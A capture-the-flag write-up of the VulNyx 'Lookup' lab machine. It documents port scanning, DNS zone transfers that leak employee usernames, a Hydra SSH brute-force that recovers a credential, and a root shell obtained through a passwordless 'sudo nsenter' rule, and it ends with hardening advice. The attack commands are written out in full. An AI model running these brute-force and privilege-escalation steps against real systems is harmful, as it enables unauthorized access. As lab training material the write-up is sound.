# VulNyx Write-Up: Lookup

| Field      | Details                              |
|------------|--------------------------------------|
| Platform   | [VulNyx](https://vulnyx.com/)        |
| Machine    | Lookup                               |
| OS         | Linux (Debian 10)                    |
| Target IP  | `10.0.0.124`                         |
| Author     | Samurai                              |
| Date       | December 19, 2026                    |

---

## Table of Contents

1. [Reconnaissance](#1-reconnaissance)
2. [Enumeration — DNS Zone Transfer (`AXFR`)](#2-enumeration--dns-zone-transfer-axfr)
3. [Initial Access — SSH Brute-Force via Leaked Usernames](#3-initial-access--ssh-brute-force-via-leaked-usernames)
4. [Privilege Escalation — `sudo nsenter`](#4-privilege-escalation--sudo-nsenter)
5. [Summary](#5-summary)

---

## 1. Reconnaissance

Initial port discovery was performed with **RustScan**, followed by detailed service and version enumeration with **Nmap**:

```bash
nmap -A -Pn -T4 -p22,53,80 10.0.0.124 -oN nmap.out
```

**Open Ports:**

| Port  | Service | Version / Notes                                  |
|-------|---------|--------------------------------------------------|
| 22    | SSH     | OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)   |
| 53    | Domain  | Eero device dnsd (`bind.version` unavailable)    |
| 80    | HTTP    | `Apache/2.4.38 (Debian)` — Title: `Under Construction` |

The target resolved to `lookup.localdomain` (`10.0.0.124`). With DNS (`53/tcp`) exposed, enumeration focused on DNS records and zone transfers.

---

## 2. Enumeration — DNS Zone Transfer (`AXFR`)

### 2.1 — Reverse Zone Transfer (`0.0.10.in-addr.arpa`)

Initial queries and `AXFR` attempts against `lookup.localdomain` failed (`Transfer failed.`). Querying the reverse DNS zone `0.0.10.in-addr.arpa` succeeded and revealed the internal domain **`silvertech.nyx`**:

```bash
dig @10.0.0.124 0.0.10.in-addr.arpa AXFR
```

```text
0.0.10.in-addr.arpa.     86400 IN SOA ns1.silvertech.nyx. admin.silvertech.nyx. 1 3600 1800 604800 86400
0.0.10.in-addr.arpa.     86400 IN NS  ns1.silvertech.nyx.
124.0.0.10.in-addr.arpa. 86400 IN PTR ns1.silvertech.nyx.
```

### 2.2 — Forward Zone Transfer (`silvertech.nyx`)

Performing an `AXFR` zone transfer against `silvertech.nyx` dumped the entire zone, exposing `TXT` records containing employee email addresses:

```bash
dig @10.0.0.124 silvertech.nyx AXFR
```

**Discovered Records:**

| Subdomain / Record       | Type | Value                        |
|--------------------------|------|------------------------------|
| `ceo.silvertech.nyx`     | TXT  | `a.miller@silvertech.nyx`    |
| `finance.silvertech.nyx` | TXT  | `b.clark@silvertech.nyx`     |
| `hr.silvertech.nyx`      | TXT  | `m.bailey@silvertech.nyx`    |
| `it.silvertech.nyx`      | TXT  | `p.logan@silvertech.nyx`     |
| `it.silvertech.nyx`      | TXT  | `j.carter@silvertech.nyx`    |
| `it.silvertech.nyx`      | TXT  | `r.turner@silvertech.nyx`    |
| `it.silvertech.nyx`      | TXT  | `s.hughes@silvertech.nyx`    |
| `support.silvertech.nyx` | TXT  | `p.hollen@silvertech.nyx`    |
| `ns1.silvertech.nyx`     | A    | `10.0.0.124`                 |
| `www.silvertech.nyx`     | A    | `10.0.0.124`                 |

---

## 3. Initial Access — SSH Brute-Force via Leaked Usernames

The 8 usernames extracted from the `TXT` records were saved to a `users` list and tested against SSH using **Hydra** for both usernames and passwords:

```bash
hydra -L users -P users ssh://10.0.0.124
```

**Result:**

```text
[22][ssh] host: 10.0.0.124   login: m.bailey   password: b.clark
```

**Recovered credential:** `m.bailey : b.clark`

Logging in over SSH as `m.bailey` provided user access and the user flag:

```bash
m.bailey@lookup:~$ cat user.txt
523b7bc4fec097ffa533f66a1f830936
```

---

## 4. Privilege Escalation — `sudo nsenter`

Checking `sudo` privileges for `m.bailey` revealed passwordless execution of `/usr/bin/nsenter`:

```bash
m.bailey@lookup:~$ sudo -l
```

```text
User m.bailey may run the following commands on lookup:
    (root) NOPASSWD: /usr/bin/nsenter
```

Running `nsenter` with `sudo` spawns a shell directly as `root`:

```bash
m.bailey@lookup:~$ sudo nsenter /bin/sh
# cd /root
# cat root.txt
d38cf53dd5e7f99c695bd4b0fdbe3985
```

---

## 5. Summary

| Phase                | Technique                                                  | Result                              |
|----------------------|------------------------------------------------------------|-------------------------------------|
| Recon                | RustScan & Nmap service scan                               | Ports `22` (SSH), `53` (DNS), `80` (Apache) |
| Enumeration          | Reverse & forward DNS `AXFR` zone transfer                 | Domain `silvertech.nyx` & 8 usernames leaked |
| Initial Access       | Hydra SSH attack using leaked username list as passwords   | `m.bailey:b.clark`; user flag       |
| Privilege Escalation | `sudo /usr/bin/nsenter /bin/sh`                            | Root shell; root flag               |

### Key Takeaways

- **Restrict DNS zone transfers (`AXFR`).** Both the reverse zone (`0.0.10.in-addr.arpa`) and forward zone (`silvertech.nyx`) permitted unauthenticated `AXFR` requests, leaking internal infrastructure and employee usernames. Zone transfers should be restricted to authorized secondary name servers only.
- **Avoid weak or shared passwords derived from internal usernames.** Using another employee's username (`b.clark`) as an account password allowed immediate SSH compromise once the user list was enumerated.
- **Audit `sudo` rules for namespace utilities like `nsenter`.** Granting `NOPASSWD` access to `nsenter` is equivalent to full `root` shell access.
